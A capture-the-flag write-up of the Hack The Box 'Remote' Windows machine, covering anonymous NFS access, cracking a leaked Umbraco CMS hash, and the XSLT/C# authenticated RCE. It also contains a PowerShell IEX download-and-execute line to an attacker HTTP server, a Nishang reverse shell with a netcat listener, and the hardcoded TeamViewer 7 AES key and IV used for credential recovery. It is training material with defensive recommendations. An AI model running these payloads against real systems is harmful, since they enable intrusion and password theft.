# Remote — Hack The Box (CPTS practice)

**Platform:** Hack The Box
**Difficulty:** 🟢 Easy
**OS:** Windows
**Certification:** Additional practice for the CPTS (Certified Penetration Testing Specialist)
**Date solved:** 2026
**Techniques:** Anonymous NFS · Leaked Umbraco CMS database (`Umbraco.sdf`) · SHA1 hash cracking (John) · Umbraco CMS 7.12.4 Authenticated RCE · Reverse shell (Nishang) · TeamViewer — AES decryption of a stored password → Administrator
**Language:** English — [🇪🇸 Versión en español](./Remote_Writeup_ES.md)

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration](#2-enumeration)
3. [Initial access](#3-initial-access)
4. [Getting a shell](#4-getting-a-shell)
   - [Privilege escalation](#privilege-escalation)
5. [Post-exploitation and flags](#5-post-exploitation-and-flags)
6. [Lessons learned](#6-lessons-learned)
7. [Tool & command glossary](#7-tool--command-glossary)
8. [Attack flow](#8-attack-flow)

---

## 1. Reconnaissance

```bash
ping -c 1 10.129.230.172
```

> 🛠️ **`ping`** — checks host availability over ICMP. TTL **127** → **Windows** system.

![](Imagenes/01-ping.png)

Full TCP port scan:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.230.172
```

> 🛠️ **`nmap -sS -Pn -vvv --min-rate 5000 --open -n -p-`** — SYN scan of all 65535 ports: `-sS` (stealthy, never completes the TCP handshake), `-Pn` (skip host discovery, assume it's up), `--min-rate 5000` (forces a minimum packet send rate), `--open` (open ports only), `-n` (no DNS resolution, faster).

![](Imagenes/02-nmap-allports.png)

```bash
enum-nmap AllPorts
```

> 🛠️ **`enum-nmap`** — a custom script that summarizes Nmap's output: IP, detected TTL, estimated OS, and a port list ready for the next `-p`.

![](Imagenes/03-enum-nmap-herramienta-propia.png)

> 💡 16 open ports: **21 (FTP), 80 (HTTP), 111 (rpcbind), 135/139/445 (SMB/RPC), 2049 (NFS), 5985/47001 (WinRM)** plus several dynamic RPC ports.

Version and default-script scan against the detected ports:

```bash
nmap -sS -Pn -sCV -T5 -n -p21,80,111,135,139,445,2049,5985,47001,49664,49665,49666,49667,49678,49679,49680 -oN Ports 10.129.230.172
```

> 🛠️ **`-sCV`** combines `-sC` (Nmap's default scripts, the safest/most useful in their category) with `-sV` (service version detection). `-T5` speeds up the scan's timing.

![](Imagenes/04-nmap-version-servicios.png)

```
21/tcp   open  ftp     Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp   open  http    Microsoft HTTPAPI httpd 2.0
|_http-title: Home - Acme Widgets
111/tcp  open  rpcbind
2049/tcp open  nfs
```

> 💡 Nmap's `ftp-anon` script confirms the FTP server **allows anonymous login**. And, more unusual on a Windows host: port **2049 (NFS)** is open — a file-sharing protocol native to Unix/Linux, not Windows, suggesting a manually added service (perhaps for distributing backups) and therefore a possible misconfiguration.

## 2. Enumeration — valid users and BloodHound

```
http://10.129.230.172
```

![](Imagenes/05-acme-widgets-home.png)

Browsing the site (a fictitious "Acme Widgets" company), the contact section links to a login panel:

![](Imagenes/06-umbraco-login-page.png)

> 💡 The panel belongs to **Umbraco CMS** (also confirmed by the browser's technology fingerprinting, e.g. Wappalyzer) — a .NET/ASP.NET content management system. We note it for later, since we have no credentials yet.

### Why try NFS here?

The open port 2049 suggested there might be a share related to the website (backups, deployment, etc.). **NFS (Network File System)** lets a server "export" directories so other hosts can mount them as if local — and, just like with SMB, a misconfigured export can be accessible with zero authentication.

```bash
showmount -e 10.129.230.172
```

> 🛠️ **`showmount -e <IP>`** — asks the NFS service which directories ("exports") a host offers publicly, without needing to mount them first.

![](Imagenes/07-showmount-nfs-export.png)

```
Export list for 10.129.230.172:
/site_backups (everyone)
```

> 💡 The `/site_backups` export is flagged as accessible to **`everyone`** — no IP or user restriction. In practice, it's a publicly readable resource.

We mount the export:

```bash
sudo mkdir /mnt/htb_remote
sudo mount -t nfs 10.129.230.172:/site_backups /mnt/htb_remote -o nolock
```

> 🛠️ **`mount -t nfs <host>:<export> <mountpoint> -o nolock`** — mounts a remote NFS resource as if it were a local directory. `-o nolock` disables NLM file locking, useful when client/server don't support it properly (common when mounting NFS from a Windows host).

![](Imagenes/08-mkdir-mnt-htb-remote.png)
![](Imagenes/09-mount-nfs-site-backups.png)

```bash
ls -la
```

![](Imagenes/10-ls-la-webroot-app-data.png)

The content is the **entire web root** of the Umbraco site (`App_Browsers`, `bin`, `Config`, `Umbraco`, `Umbraco_Client`, `Views`...) — including the **`App_Data`** folder, where Umbraco stores its local database by default.

### Mining the CMS's local database

```bash
cd App_Data
ls
cat Umbraco.sdf
strings Umbraco.sdf > credentials
```

> 🛠️ **`Umbraco.sdf`** is a **SQL Server Compact (SQL CE)** database file — the embedded engine Umbraco uses by default when no full SQL Server is configured. It's binary: `cat` just shows unreadable noise.
>
> 🛠️ **`strings <file>`** — extracts every printable character sequence above a minimum length from a binary file, ignoring the rest of the non-text bytes. It's the go-to tool for "fishing" plaintext (passwords, paths, connection strings...) out of any binary format without needing to understand its internal structure.

![](Imagenes/11-cd-app-data-strings-umbraco-sdf.png)

![](Imagenes/12-strings-umbraco-sdf-hashes.png)

Among the binary noise of the database, recognizable user records appear, with their email, hash algorithm, and password hash:

```
admin   admin@htb.local   {"hashAlgorithm":"SHA1"}   <hash>
smith   smith@htb.local   {"hashAlgorithm":"HMACSHA256"}   <hash>
ssmith  ssmith@htb.local  {"hashAlgorithm":"HMACSHA256"}   <hash>
```

> 💡 Three distinct accounts, using **two different hash algorithms**: `admin` uses SHA1 (no visible salt in this dump), while `smith`/`ssmith` use HMAC-SHA256 — far more expensive to brute-force. The weakest hash is almost always the entry point.

## 3. Initial access — cracking admin's hash

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

> 🛠️ **`john --wordlist=<wordlist> <hash_file>`** — dictionary attack with **John the Ripper**: tries each word from the file (here, `rockyou.txt`, the most commonly used leaked wordlist in CTF/pentesting) against the hash, auto-detecting the hash type from its format.

![](Imagenes/13-john-crack-admin-hash-rockyou.png)

```
baconandcheese
```

```
admin@htb.local:baconandcheese
```

![](Imagenes/14-credenciales-admin-baconandcheese.png)

We log into Umbraco's admin panel (`/umbraco`) with that credential — it works. From the user management section we confirm `admin` belongs to the **Administrators** group (with access to "Sensitive data"):

> 🛠️ **`/umbraco` panel** — the CMS's administration backend, where users, content, templates and (relevant for the next step) packages/templates with executable code are managed.

![](Imagenes/15-umbraco-user-management-admin-ssmith.png)

## 4. Getting a shell

```bash
searchsploit umbraco
```

> 🛠️ **`searchsploit <term>`** — searches the local Exploit-DB database for exploits related to the given software.

![](Imagenes/16-searchsploit-umbraco.png)

The CMS version (7.x) matches an **authenticated remote code execution** exploit:

```bash
searchsploit -m aspx/webapps/46153.py
```

> 🛠️ **`searchsploit -m <path>`** — copies ("mirrors") the given exploit from the local database to the current working directory, ready to edit and run.

![](Imagenes/17-searchsploit-copy-exploit-46153.png)

```python
# Exploit Title: Umbraco CMS - Remote Code Execution by authenticated administrators
payload = '<?xml version="1.0"?><xsl:stylesheet version="1.0" \
xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" \
xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">\
<msxsl:script language="C#" implements-prefix="csharp_user">public string xml() \
{ string cmd = ""; System.Diagnostics.Process proc = new System.Diagnostics.Process();\
 proc.StartInfo.FileName = "calc.exe"; proc.StartInfo.Arguments = cmd;\
 proc.StartInfo.UseShellExecute = false; proc.StartInfo.RedirectStandardOutput = true; \
 proc.Start(); string output = proc.StandardOutput.ReadToEnd(); return output; } \
 </msxsl:script><xsl:template match="/"> <xsl:value-of select="csharp_user:xml()"/>\
 </xsl:template> </xsl:stylesheet> ';

login = "XXXX"; password="XXXX"; host = "XXXX";
```

![](Imagenes/18-exploit-umbraco-rce-payload-template.png)

### What is this vulnerability and why does it work?

Umbraco lets an authenticated administrator upload and execute **XSLT templates**, an XML transformation language. Its .NET engine supports a proprietary extension, **`<msxsl:script>`**, which allows **embedding and executing arbitrary C# code** inside the template itself — a legitimate feature meant for advanced transformation logic, but which is effectively **server-side code execution** available to any administrator. The exploit automates: authenticating, injecting a template with this payload, and forcing its evaluation. The public PoC launches `calc.exe`; real exploitation requires swapping it for something that gives us access.

We prepare a PowerShell reverse shell using the **Nishang** framework:

```bash
wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1
mv Invoke-PowerShellTcp.ps1 PS1.ps1
```

> 🛠️ **Nishang** — a collection of offensive PowerShell scripts. `Invoke-PowerShellTcp` opens an interactive PowerShell session against a remote (reverse shell) or local (bind shell) listener.

![](Imagenes/19-wget-nishang-invoke-powershelltcp.png)
![](Imagenes/20-mv-invoke-powershelltcp-ps1.png)

```bash
nano PS1.ps1
```

> 🛠️ The script only defines the `Invoke-PowerShellTcp` function but doesn't call it — a line must be appended at the end invoking it with our parameters.

![](Imagenes/21-nano-ps1-sinopsis.png)

We append to the end of the file:

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.15.31 -Port 4444
```

![](Imagenes/22-ps1-linea-reverse-ip-port.png)

We serve the script over HTTP and open the listener that will catch the shell:

```bash
python3 -m http.server 8080
```

> 🛠️ **`python3 -m http.server <port>`** — spins up a minimal HTTP server serving the current directory; lets the victim fetch the script via `IEX(New-Object Net.WebClient).downloadString(...)` without needing SMB or FTP.

![](Imagenes/23-python3-http-server-8080.png)

```bash
nc -lvnp 4444
```

> 🛠️ **`nc -lvnp <port>`** — `netcat` in listen mode (`-l`), verbose (`-v`), no DNS resolution (`-n`), on the given port (`-p`). This is the listener that receives the incoming reverse shell connection.

![](Imagenes/24-nc-listener-4444.png)

We modify the exploit's payload: instead of launching `calc.exe`, the command downloads and executes our script in memory via PowerShell, and we fill in the valid credentials:

```
cmd = "/c powershell IEX(New-Object Net.WebClient).downloadString('http://10.10.15.31:8080/PS1.ps1')"
login = "admin@htb.local"; password="baconandcheese"; host = "http://10.129.230.172";
```

> 🛠️ **`IEX(New-Object Net.WebClient).downloadString(url)`** (*Invoke-Expression*) — downloads a URL's content as text and **executes it directly in memory** as PowerShell code, without writing any file to disk — a classic *fileless execution* technique to evade file-based controls.

![](Imagenes/25-exploit-payload-modificado-powershell-iex.png)

```bash
python3 46153.py
```

The HTTP server logs the `.ps1` request, and the listener catches the connection:

![](Imagenes/26-shell-remote-dollar-obtenida.png)

```
Windows PowerShell running as user REMOTE$ on REMOTE
```

> 💡 The shell comes back as **`REMOTE$`** — the trailing `$` is the standard Windows notation for a **machine/service account**, in this case the identity under which the web server process (IIS / `w3wp.exe`) runs, not a real interactive user account.

## Privilege escalation

```
dir C:\Users
cd Public\Desktop
dir
```

> 🛠️ The standard first step after any new shell: check what users exist and what's accessible on their desktops/profiles.

![](Imagenes/27-dir-users-public-desktop-user-txt.png)

In `C:\Users\Public\Desktop` we find `user.txt` next to a shortcut (`.lnk`) to **TeamViewer 7**.

> 💡 A shortcut to remote-access software on a shared desktop is a strong lead: such software often stores credentials (session or unattended access) somewhere recoverable — worth checking.

```bash
locate teamviewer | grep metasploit
```

> 🛠️ **`locate`** — fast filename search using an indexed database (`mlocate`), much quicker than `find` for locating scripts or modules already installed on Kali itself.

![](Imagenes/28-locate-teamviewer-metasploit.png)

Metasploit ships a module built exactly for this: `post/windows/gather/credentials/teamviewer_passwords.rb`.

![](Imagenes/29-teamviewer-passwords-rb-modulo.png)

```ruby
def app_list
  keys = [
    'HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7',
    'HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version8',
    ...
  ]
```

> 💡 The module's own source code documents which registry keys TeamViewer has historically used to store its encrypted credentials, depending on the installed version.

![](Imagenes/30-app-list-claves-registro-teamviewer.png)

### What is `SecurityPasswordAES` and why is it recoverable?

TeamViewer (in old versions, like version 7 here) encrypts the unattended remote-access password with **AES-128-CBC** and stores it in the registry value **`SecurityPasswordAES`**. The underlying problem: that version uses a **fixed key and IV (initialization vector), hardcoded directly into the application's binary** — meaning they are **identical across every installation** of that same TeamViewer version worldwide. Metasploit's module documents them in plain text:

```ruby
key = "\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"
iv  = "\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
aes = OpenSSL::Cipher.new('AES-128-CBC')
```

> 🛠️ **AES-128-CBC** — symmetric block cipher; its security relies entirely on keeping the **key** secret. If the key is public (as here, embedded in a binary distributed to everyone), encryption provides no real protection, no matter how strong the algorithm.

![](Imagenes/31-key-iv-aes-hardcodeados.png)

We extract the encrypted value directly from the compromised machine's registry:

```powershell
(Get-ItemProperty HKLM:\SOFTWARE\WOW6432Node\TeamViewer\Version7).SecurityPasswordAES
```

> 🛠️ **`Get-ItemProperty`** — PowerShell cmdlet to read Windows registry values; here it returns the encrypted byte array exactly as stored.

![](Imagenes/32-get-itemproperty-securitypasswordaes.png)

With those bytes, plus the already-known key and IV, AES-128-CBC decryption (e.g. with CyberChef):

> 🛠️ **CyberChef** — a web-based "recipe" tool for transforming data (encode/decode, encrypt/decrypt, convert formats...) visually, without writing code. Here, the "AES Decrypt" recipe is used with the key and IV from the Metasploit module and the bytes extracted from the registry as input.

![](Imagenes/33-cyberchef-decrypt-aes-r3m0te.png)

> 🔒 The resulting plaintext password is not published in this writeup on purpose, so as not to hand the answer to anyone practicing this same machine — the full procedure to obtain it is documented above.

We validate the recovered credential against the WinRM service:

```bash
crackmapexec winrm 10.129.230.172 -u 'Administrator' -p '<decrypted password>'
```

> 🛠️ **`crackmapexec winrm -u -p`** — validates a username/password pair against the WinRM service (5985/tcp) without opening a full session; `(Pwn3d!)` indicates the account is not only valid but also has administrative privileges on the host.

![](Imagenes/34-crackmapexec-winrm-administrator-pwn3d.png)

```bash
evil-winrm -u 'administrator' -p '<decrypted password>' -i 10.129.230.172
```

![](Imagenes/35-evil-winrm-login-administrator.png)

## 5. Post-exploitation and flags

```
cd C:\Users\Administrator\Desktop
dir
```

![](Imagenes/36-root-txt-desktop-administrator.png)

Administrator shell confirmed on the host — full compromise established.

> 🔒 The exact contents of `user.txt` and `root.txt` are not published in this writeup on purpose, so as not to hand the answer to anyone practicing this same machine — the full path to each is documented in sections §4 and §5.

## 6. Lessons learned

| Vulnerability | Where | Impact |
|----------------|-------|---------|
| NFS export `/site_backups` accessible without authentication or host restriction (`everyone`) | Port 2049 | Full read access to the web root, including the CMS database |
| Application database (`Umbraco.sdf`) with user hashes reachable via the NFS backup | `App_Data` | Allows extracting and cracking credentials offline, without touching the web service or generating failed-auth logs |
| SHA1 password hash with no computational cost, crackable with a common wordlist | `admin` account | Full administrative access to the CMS |
| Legitimate XSLT template functionality with code extensions (`msxsl:script`) available to administrators | Umbraco CMS 7.12.4 | Authenticated remote code execution |
| TeamViewer password encrypted with a fixed, public key/IV, identical across every install of that version | Windows registry, `TeamViewer\Version7` | Any attacker with registry read access recovers the plaintext password |

## Defensive recommendations

- Restrict NFS exports to specific hosts via their access control list — never leave `everyone`; and, in general, never expose full application backups over an unauthenticated network share.
- Keep the CMS (Umbraco or otherwise) up to date, and restrict or disable code-execution template features unless strictly necessary.
- Never reuse weak passwords for administrative accounts; enforce complexity policies, and migrate legacy unsalted hashes (SHA1) to modern, computationally expensive algorithms (bcrypt, Argon2).
- Uninstall remote-access software (TeamViewer or otherwise) when no longer needed, and keep it updated — an old version with a fixed encryption key is, in practice, a plaintext password for anyone with local registry read access.

## 7. Tool & command glossary

| Tool / command | What it's for |
|------------------------|-----------------|
| `ping` / `nmap` | Host discovery and port/service enumeration |
| `enum-nmap` | Custom script that summarizes Nmap's output |
| `showmount -e` | Lists the NFS exports a host offers publicly |
| `mount -t nfs ... -o nolock` | Mounts a remote NFS export as a local directory |
| **`strings`** | Extracts printable text strings from a binary file — key for fishing secrets out of embedded databases |
| **Umbraco.sdf (SQL Server Compact)** | Umbraco CMS's default embedded database; contains users and hashes |
| `john --wordlist` | Dictionary attack against a hash with John the Ripper |
| `searchsploit` / `searchsploit -m` | Searches and locally copies exploits from Exploit-DB |
| **`msxsl:script` (XSLT + C#)** | Microsoft-proprietary extension allowing C# code embedded in an XSLT template to execute — the basis of Umbraco's RCE |
| **Nishang / `Invoke-PowerShellTcp`** | Offensive PowerShell script framework; this function opens an interactive reverse/bind shell |
| `python3 -m http.server` | Minimal HTTP server for serving payloads to the victim |
| `nc -lvnp` | `netcat` listener to catch a reverse shell |
| **`IEX(New-Object Net.WebClient).downloadString(...)`** | Downloads and executes PowerShell code in memory, without touching disk (*fileless*) |
| `locate` | Fast filename search via the `mlocate` index |
| **`SecurityPasswordAES` (TeamViewer)** | Registry value where TeamViewer < 8 stores the encrypted unattended-access password |
| **AES-128-CBC with a fixed key** | Symmetric encryption that protects nothing if the key is public/hardcoded — TeamViewer 7's case |
| CyberChef | Web tool for transforming/encrypting/decrypting data via visual "recipes" |
| `crackmapexec winrm -u -p` | Validates credentials against WinRM and flags administrative privileges (`Pwn3d!`) |
| `evil-winrm` | Client for remote Windows management (WinRM) sessions |

## 8. Attack flow

```mermaid
flowchart TD
    A["Enumerate exposed services"] --> B{"Is there an unrestricted\nNFS export?"}
    B -- no --> Z["Look for another vector"]
    B -- yes --> C["Mount the export and\nreview its content"]
    C --> D{"Does it contain the web\nroot or sensitive app files\n(e.g. App_Data)?"}
    D -- no --> Z
    D -- yes --> E["Extract text from binary\nfiles with 'strings'\n(databases, configs)"]
    E --> F{"Do readable user\nhashes show up?"}
    F -- no --> Z
    F -- yes --> G["Crack the weakest hash\nwith a wordlist"]
    G --> H["Authenticate to the CMS's\nadmin panel"]
    H --> I{"Does that CMS version have a\nknown authenticated RCE\nexploit (searchsploit)?"}
    I -- no --> Z
    I -- yes --> J["Adapt the exploit's payload\nto download and run\na reverse shell"]
    J --> K["Shell as a service account\n(not an administrator)"]
    K --> L{"Any trace of remote-access\nsoftware with a saved\npassword (e.g. a desktop\nshortcut)?"}
    L -- no --> M["Look for another\nescalation path"]
    L -- yes --> N{"Does that software version\nencrypt the password with a\nFIXED, public key/IV?"}
    N -- no --> M
    N -- yes --> O["Extract the encrypted\nvalue from the registry"]
    O --> P["Decrypt with the known\nkey/IV (CyberChef / script)"]
    P --> Q["Plaintext password for a\nhigh-privilege account\n→ full compromise"]
```

> 💡 **The why behind each step:** an NFS export with no host restriction is equivalent to granting read access to anyone who can reach that port — and it's always worth mounting it, even when the service "looks like" just backups. Inside binary application files, `strings` is the first tool to try: many embedded database formats store credentials in plain text between their binary pages. Umbraco's RCE is a good example of how a **legitimate, documented** feature (running C# inside templates) becomes an attack vector simply by being available to a role that doesn't need that power. Finally, any remote-access software that stores encrypted passwords deserves scrutiny: if the encryption key is fixed and public (as historically happened with TeamViewer), the algorithm's "strong" encryption provides no real protection.

---

*Written by [Arabot](https://github.com/Caan31) · Hack The Box · CPTS practice · 2026*
